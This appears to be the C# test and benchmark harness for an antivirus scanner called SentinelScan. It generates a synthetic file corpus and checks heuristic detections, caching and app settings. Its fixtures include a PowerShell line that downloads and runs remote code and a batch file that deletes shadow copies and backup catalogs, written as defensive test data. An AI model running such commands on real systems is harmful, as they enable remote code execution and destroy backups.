using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Threading;
using System.Threading.Tasks;
using SentinelScan.Models;
using SentinelScan.Services;

namespace SentinelScan.Tests
{
    internal static class Program
    {
        private static int _passed;
        private static int _failed;

        private static void Check(string name, bool condition, string detail = "")
        {
            if (condition) { _passed++; Console.WriteLine($"PASS {name}"); }
            else { _failed++; Console.WriteLine($"FAIL {name} {detail}"); }
        }

        public static async Task<int> Main(string[] args)
        {
            string mode = args.Length > 0 ? args[0] : "test";
            if (mode == "bench" || mode == "benchdeep")
            {
                string corpus = args.Length > 1 ? args[1] : Path.Combine(Path.GetTempPath(), "sentinelscan-corpus");
                return await Bench(corpus, mode == "benchdeep");
            }
            return await Tests();
        }

        private static (AppDataStore store, HeuristicScannerService scanner) MakeScanner()
        {
            var store = new AppDataStore();
            store.Settings.AutoQuarantineCriticalRealtime = false;
            var defs = new DefinitionsService(store);
            return (store, new HeuristicScannerService(store, defs, null));
        }

        private static void GenerateCorpus(string root, int count = 2600)
        {
            if (Directory.Exists(root) && Directory.EnumerateFiles(root, "*", SearchOption.AllDirectories).Count() >= count)
                return;
            if (Directory.Exists(root)) Directory.Delete(root, true);
            Directory.CreateDirectory(root);
            var rng = new Random(42);
            string[] exts = { ".txt", ".md", ".jpg", ".png", ".pdf", ".dll", ".exe", ".js", ".ps1", ".zip", ".docx", ".mp4" };
            byte[] block = new byte[8192];
            for (int i = 0; i < count; i++)
            {
                string dir = Path.Combine(root, "d" + (i % 40));
                Directory.CreateDirectory(dir);
                string ext = exts[i % exts.Length];
                string path = Path.Combine(dir, $"file-{i:D4}{ext}");
                int size = 1024 + rng.Next(0, 380 * 1024);
                using var fs = new FileStream(path, FileMode.Create, FileAccess.Write);
                if (ext == ".exe" || ext == ".dll")
                {
                    // Fake PE header (harmless bytes, not a real program)
                    byte[] header = new byte[512];
                    header[0] = (byte)'M'; header[1] = (byte)'Z';
                    BitConverter.GetBytes(128).CopyTo(header, 0x3C);
                    header[128] = (byte)'P'; header[129] = (byte)'E';
                    fs.Write(header, 0, header.Length);
                }
                int written = 0;
                while (written < size)
                {
                    rng.NextBytes(block);
                    // Mix compressible text so entropy varies
                    if (i % 3 == 0)
                        for (int k = 0; k < block.Length; k++) block[k] = (byte)('a' + (block[k] % 20));
                    int n = Math.Min(block.Length, size - written);
                    fs.Write(block, 0, n);
                    written += n;
                }
            }
            // Harmless detection fixtures
            File.WriteAllText(Path.Combine(root, "invoice.pdf.exe"), "not a real program, double extension fixture");
            File.WriteAllText(Path.Combine(root, "how_to_decrypt_files.txt"), "Your files have been encrypted. To decrypt, send bitcoin payment to the wallet and contact us before the deadline. Harmless synthetic fixture.");
            File.WriteAllText(Path.Combine(root, "stage.ps1"), "$x = New-Object Net.WebClient; IEX($x.DownloadString('https://example.invalid/a')) -EncodedCommand AAAA FromBase64String");
            File.WriteAllText(Path.Combine(root, "wipe.bat"), "vssadmin delete shadows /all /quiet\r\nwbadmin delete catalog -quiet\r\n");
            byte[] pe = new byte[2048];
            pe[0] = (byte)'M'; pe[1] = (byte)'Z';
            BitConverter.GetBytes(128).CopyTo(pe, 0x3C);
            pe[128] = (byte)'P'; pe[129] = (byte)'E';
            File.WriteAllBytes(Path.Combine(root, "photo.jpg"), pe);
            // Standard AV verification test file (EICAR, harmless by design)
            File.WriteAllText(Path.Combine(root, "eicar.com.txt"),
                @"X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*");
        }

        private static async Task<int> Bench(string corpus, bool deepOnly = false)
        {
            GenerateCorpus(corpus);
            long bytes = Directory.EnumerateFiles(corpus, "*", SearchOption.AllDirectories)
                .Sum(f => new FileInfo(f).Length);
            Console.WriteLine($"corpus={corpus} bytes={bytes}");
            var (_, scanner) = MakeScanner();
            foreach (ScanModeType mode in deepOnly ? new[] { ScanModeType.Deep } : new[] { ScanModeType.Quick, ScanModeType.Deep })
            {
                for (int run = 1; run <= 2; run++)
                {
                    var sw = Stopwatch.StartNew();
                    ScanSummary s = await scanner.RunScanAsync(mode, new[] { corpus }, null, CancellationToken.None);
                    sw.Stop();
                    string rules = string.Join(", ", s.Findings.GroupBy(f => f.RuleId).OrderBy(g => g.Key).Select(g => $"{g.Key}={g.Count()}"));
                    Console.WriteLine($"{mode} run{run}: {sw.Elapsed.TotalSeconds:F2}s files={s.FilesScanned} " +
                        $"filesPerSec={s.FilesScanned / Math.Max(0.001, sw.Elapsed.TotalSeconds):F0} " +
                        $"findings={s.Findings.Count} critical={s.CriticalCount} clean={s.CleanFilesCount} skipped={s.SkippedFiles}");
                    Console.WriteLine($"{mode} run{run} rules: {rules}");
                }
            }
            return 0;
        }

        private static async Task<int> Tests()
        {
            string root = Path.Combine(Path.GetTempPath(), "sentinelscan-test-" + Guid.NewGuid().ToString("N"));
            Directory.CreateDirectory(root);
            try
            {
                var (store, scanner) = MakeScanner();
                Check("data dir exists", Directory.Exists(store.BaseDirectory), store.BaseDirectory);
                Console.WriteLine($"dataDir={store.BaseDirectory} portable={store.IsPortable}");

                GenerateCorpus(Path.Combine(root, "corpus"), 260);
                string corpus = Path.Combine(root, "corpus");
                ScanSummary quick = await scanner.RunScanAsync(ScanModeType.Quick, new[] { corpus }, null, CancellationToken.None);
                Check("quick scans files", quick.FilesScanned > 200, quick.FilesScanned.ToString());
                Check("double extension detected", quick.Findings.Any(f => f.RuleId == "HEUR.DoubleExtension"));
                Check("ransom note detected", quick.Findings.Any(f => f.RuleId == "HEUR.RansomNotePattern"));
                Check("script stager detected", quick.Findings.Any(f => f.RuleId == "HEUR.ScriptFileless"));
                Check("shadow wipe detected", quick.Findings.Any(f => f.RuleId == "HEUR.RansomwareShadowWipe"));
                Check("disguised PE detected", quick.Findings.Any(f => f.RuleId == "HEUR.DisguisedPE"));
                Check("test hash detected", quick.Findings.Any(f => f.RuleId == "SIG.KnownTestHash"));
                Check("threat categories clear", quick.Findings.All(f => !string.IsNullOrWhiteSpace(f.ThreatCategory))
                    && quick.Findings.Any(f => f.ThreatCategory == "Ransomware"));

                // Clean corpus: harmless files must stay clean (0 findings).
                // Normal docs/media/archives, benign exe/dll (even packed-
                // looking high entropy), ransom-note NAME with help content,
                // PUP name without a native binary, plain exe email attachment.
                string cleanDir = Path.Combine(root, "clean");
                Directory.CreateDirectory(cleanDir);
                File.WriteAllText(Path.Combine(cleanDir, "notes.txt"), "Weekly notes. Remember to decrypt the backup archive with the team password manager.");
                File.WriteAllText(Path.Combine(cleanDir, "how_to_decrypt_files.txt"), "Help: open Settings, choose Restore, and pick your backup. No payment or contact needed, this is the normal help page with padding.");
                File.WriteAllText(Path.Combine(cleanDir, "report.pdf"), "%PDF-1.4 normal report content, nothing malicious here at all, padding padding");
                var rngClean = new Random(7);
                byte[] noise = new byte[200000]; rngClean.NextBytes(noise);
                File.WriteAllBytes(Path.Combine(cleanDir, "photo.jpg"), noise.Take(50000).ToArray());
                File.WriteAllBytes(Path.Combine(cleanDir, "archive.zip"), noise.Take(80000).ToArray());
                byte[] benignPe = new byte[200000]; rngClean.NextBytes(benignPe);
                benignPe[0] = (byte)'M'; benignPe[1] = (byte)'Z';
                BitConverter.GetBytes(128).CopyTo(benignPe, 0x3C);
                benignPe[128] = (byte)'P'; benignPe[129] = (byte)'E';
                File.WriteAllBytes(Path.Combine(cleanDir, "MyApp.exe"), benignPe); // high entropy, normal location
                File.WriteAllBytes(Path.Combine(cleanDir, "MyLib.dll"), benignPe);
                File.WriteAllText(Path.Combine(cleanDir, "xmrig-notes.exe"), "just a text file with a miner-sounding name, not a program");
                File.WriteAllText(Path.Combine(cleanDir, "mail.eml"), "From: a@example.com\r\nContent-Disposition: attachment; filename=\"setup.exe\"\r\n\r\nhello");
                File.WriteAllText(Path.Combine(cleanDir, "script.ps1"), "Write-Host 'hello world, normal admin script'");
                ScanSummary cleanScan = await scanner.RunScanAsync(ScanModeType.Deep, new[] { cleanDir }, null, CancellationToken.None);
                Check("clean corpus zero findings", cleanScan.Findings.Count == 0,
                    string.Join(",", cleanScan.Findings.Select(f => f.FileName + ":" + f.RuleId)));

                ScanSummary deep = await scanner.RunScanAsync(ScanModeType.Deep, new[] { corpus }, null, CancellationToken.None);
                Check("deep same findings", deep.Findings.Count == quick.Findings.Count,
                    $"quick={quick.Findings.Count} deep={deep.Findings.Count}");

                // Cache: second run same findings; touching a clean file invalidates only it
                ScanSummary again = await scanner.RunScanAsync(ScanModeType.Deep, new[] { corpus }, null, CancellationToken.None);
                Check("cached run same findings", again.Findings.Count == deep.Findings.Count);
                string cleanFile = Directory.EnumerateFiles(corpus, "*.txt", SearchOption.AllDirectories)
                    .First(f => !f.Contains("how_to") && !f.Contains("eicar"));
                File.AppendAllText(cleanFile, "changed");
                File.SetLastWriteTimeUtc(cleanFile, DateTime.UtcNow.AddMinutes(5));
                ScanSummary afterTouch = await scanner.RunScanAsync(ScanModeType.Deep, new[] { corpus }, null, CancellationToken.None);
                Check("cache invalidation keeps findings", afterTouch.Findings.Count == deep.Findings.Count);

                // Cancel
                using var cts = new CancellationTokenSource();
                cts.Cancel();
                ScanSummary cancelled = await scanner.RunScanAsync(ScanModeType.Deep, new[] { corpus }, null, cts.Token);
                Check("cancel honoured", cancelled.WasCancelled);

                // Portable path logic
                Check("portable dir name", AppDataStore.PortableDirectoryName == "SentinelScan-data");
                string fakeExeDir = Path.Combine(root, "app");
                Directory.CreateDirectory(Path.Combine(fakeExeDir, "SentinelScan-data"));
                Check("portable detected beside app", AppDataStore.IsPortableDirectoryPresent(fakeExeDir));
                Check("portable not detected elsewhere", !AppDataStore.IsPortableDirectoryPresent(root));

                // Merge-safe copy: existing destination files are never overwritten
                string src = Path.Combine(root, "src"); string dst = Path.Combine(root, "dst");
                Directory.CreateDirectory(src); Directory.CreateDirectory(dst);
                File.WriteAllText(Path.Combine(src, "settings.json"), "new");
                File.WriteAllText(Path.Combine(dst, "settings.json"), "keep-me");
                File.WriteAllText(Path.Combine(src, "history.json"), "hist");
                int copied = AppDataStore.CopyDataMergeSafe(src, dst);
                Check("merge copies missing only", copied == 1 && File.ReadAllText(Path.Combine(dst, "settings.json")) == "keep-me"
                    && File.Exists(Path.Combine(dst, "history.json")), $"copied={copied}");

                // Settings round-trip incl. single update toggle source of truth
                store.Settings.CheckUpdatesOnStartup = false;
                store.SaveSettings();
                var store2 = new AppDataStore();
                Check("settings persist", store2.Settings.CheckUpdatesOnStartup == false);
                store2.Settings.CheckUpdatesOnStartup = true;
                store2.SaveSettings();

                // Theme picker data
                Check("simple theme set", SentinelScan.Themes.ThemeManager.ThemeNames.Length <= 7,
                    string.Join(",", SentinelScan.Themes.ThemeManager.ThemeNames));
                Check("device theme resolves", SentinelScan.Themes.ThemeManager.GetPalette("Device") != null);
                SentinelScan.Themes.ThemeManager.SetTheme("Daylight");
                Check("light theme applies", SentinelScan.Themes.ThemeManager.Current.IsLight);
                SentinelScan.Themes.ThemeManager.SetTheme("Midnight");
                Check("dark theme applies", !SentinelScan.Themes.ThemeManager.Current.IsLight);

                // Updater asset naming (portable stays portable)
                string normal = UpdateCheckerService.GetPreferredPlatformAssetName(portable: false);
                string portable = UpdateCheckerService.GetPreferredPlatformAssetName(portable: true);
                Check("updater asset names", normal.Contains("SentinelScan-") && portable.Contains("SentinelScan-"),
                    $"{normal} / {portable}");
                if (OperatingSystem.IsWindows())
                    Check("windows portable asset is portable zip", portable.Contains("portable") && portable.EndsWith(".zip"), portable);

                // Devices: real drives only, deduped, no pseudo mounts
                var linux = DeviceFilter.Filter(new[]
                {
                    new DeviceCandidate("/", true, 100, "Fixed"),
                    new DeviceCandidate("/tmp", true, 10, "Ram"),
                    new DeviceCandidate("/tmp", true, 10, "Ram"),
                    new DeviceCandidate("/sys", true, 0, "Ram"),
                    new DeviceCandidate("/dev", true, 10, "Ram"),
                    new DeviceCandidate("/dev/shm", true, 10, "Ram"),
                    new DeviceCandidate("/proc", true, 10, "Ram"),
                    new DeviceCandidate("/run", true, 10, "Ram"),
                    new DeviceCandidate("/media/haidar/USB", true, 50, "Removable"),
                }, isWindows: false, isMacOS: false);
                Check("linux devices real only", linux.Count == 2 && linux[0].Root == "/"
                    && linux.Any(c => c.Root == "/media/haidar/USB"),
                    string.Join(",", linux.Select(c => c.Root)));
                var win = DeviceFilter.Filter(new[]
                {
                    new DeviceCandidate("C:\\", true, 100, "Fixed"),
                    new DeviceCandidate("D:\\", true, 50, "Fixed"),
                    new DeviceCandidate("c:\\", true, 100, "Fixed"),
                    new DeviceCandidate("\\\\server\\share", true, 50, "Network"),
                }, isWindows: true, isMacOS: false);
                Check("windows devices letters deduped", win.Count == 2 && win[0].Root.StartsWith("C:"),
                    string.Join(",", win.Select(c => c.Root)));
                var mac = DeviceFilter.Filter(new[]
                {
                    new DeviceCandidate("/", true, 100, "Fixed"),
                    new DeviceCandidate("/Volumes/USB", true, 50, "Removable"),
                    new DeviceCandidate("/System/Volumes/Data", true, 100, "Fixed"),
                    new DeviceCandidate("/dev", true, 10, "Ram"),
                }, isWindows: false, isMacOS: true);
                Check("mac devices volumes only", mac.Count == 2,
                    string.Join(",", mac.Select(c => c.Root)));

                Check("version is 6.6.0", UpdateCheckerService.CurrentVersionString == "6.6.0",
                    UpdateCheckerService.CurrentVersionString);
            }
            finally
            {
                try { Directory.Delete(root, true); } catch { }
            }
            Console.WriteLine($"RESULT passed={_passed} failed={_failed}");
            return _failed == 0 ? 0 : 1;
        }
    }
}
